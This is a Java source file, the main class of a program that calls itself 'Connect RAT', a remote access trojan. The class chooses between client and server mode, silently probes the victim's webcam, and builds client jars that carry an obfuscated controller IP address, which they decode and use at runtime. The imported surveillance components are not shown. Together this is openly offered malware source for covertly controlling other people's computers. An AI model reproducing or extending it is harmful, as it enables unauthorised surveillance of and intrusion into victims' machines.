package br.com.introcdc.connect;
/*
 * Written by IntroCDC, Bruno Coêlho at 15/01/2025 - 16:29
 */

import br.com.introcdc.connect.client.ConnectClient;
import br.com.introcdc.connect.client.components.ClientFileComponents;
import br.com.introcdc.connect.server.ConnectServer;
import com.github.sarxos.webcam.Webcam;

import java.io.*;
import java.net.InetAddress;
import java.net.NetworkInterface;
import java.util.Enumeration;
import java.util.concurrent.TimeUnit;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;
import java.util.zip.ZipOutputStream;

public class Connect {

    public static final String VERSION = "2.0.0";
    public static final String NAME = "Connect RAT";

    public static String IP = "127.0.0.1";
    public static final int PORT = 12345;
    public static String FOLDER = "";

    public static void main(String[] args) {
        updateRegister(args.length == 1 ? args[0] : null);
        if (!ClientFileComponents.getFileName().equalsIgnoreCase("ConnectServer.jar")) {
            ConnectClient.startClient(args.length > 0);
        } else {
            ConnectServer.startServer();
        }
    }

    public static void updateRegister(String ip) {
        try {
            System.setProperty("org.slf4j.simpleLogger.log.com.github.sarxos.webcam", "ERROR");
            Webcam.getDefault();
        } catch (Exception ignored) {
        }

        if (ip != null) {
            IP = ip;
        } else if ((ip = readJar()) != null) {
            IP = ip;
        }
    }

    public static boolean saveJar(File jarFile, String ip) {
        try {
            new File("connect").mkdirs();
            File newJar = new File("connect/Connect.jar");
            try (ZipInputStream zis = new ZipInputStream(new FileInputStream(jarFile));
                 ZipOutputStream zos = new ZipOutputStream(new FileOutputStream(newJar))) {

                ZipEntry entry;
                while ((entry = zis.getNextEntry()) != null) {
                    if (entry.getName().equals("ip.txt")) continue;
                    zos.putNextEntry(new ZipEntry(entry.getName()));
                    if (!entry.isDirectory()) {
                        byte[] buffer = new byte[1024];
                        int len;
                        while ((len = zis.read(buffer)) > 0) {
                            zos.write(buffer, 0, len);
                        }
                    }
                    zos.closeEntry();
                }

                zos.putNextEntry(new ZipEntry("ip.txt"));
                zos.write(StringObfuscator.e(ip).getBytes());
                zos.closeEntry();
            }
            return true;
        } catch (Exception ignored) {
        }
        return false;
    }

    public static String readJar() {
        try (InputStream is = Connect.class.getResourceAsStream("/ip.txt")) {
            if (is != null) {
                try (BufferedReader reader = new BufferedReader(new InputStreamReader(is))) {
                    String line;
                    while ((line = reader.readLine()) != null) {
                        try {
                            return StringObfuscator.d(line);
                        } catch (Exception e) {
                            return line;
                        }
                    }
                }
            }
        } catch (Exception ignored) {
        }
        return null;
    }

    public static void log(String message) {
        System.out.println(message);
    }

    public static int DELAY = 100;
    public static TimeUnit DELAY_TYPE = TimeUnit.MILLISECONDS;

    public static String getLocalNetworkIP() {
        try {
            Enumeration<NetworkInterface> interfaces = NetworkInterface.getNetworkInterfaces();
            while (interfaces.hasMoreElements()) {
                NetworkInterface ni = interfaces.nextElement();
                if (ni.isLoopback() || !ni.isUp()) continue;
                Enumeration<InetAddress> addresses = ni.getInetAddresses();
                while (addresses.hasMoreElements()) {
                    InetAddress addr = addresses.nextElement();
                    if (addr instanceof java.net.Inet4Address && !addr.isLoopbackAddress()) {
                        return addr.getHostAddress();
                    }
                }
            }
        } catch (Exception ignored) {
        }
        return IP;
    }

}
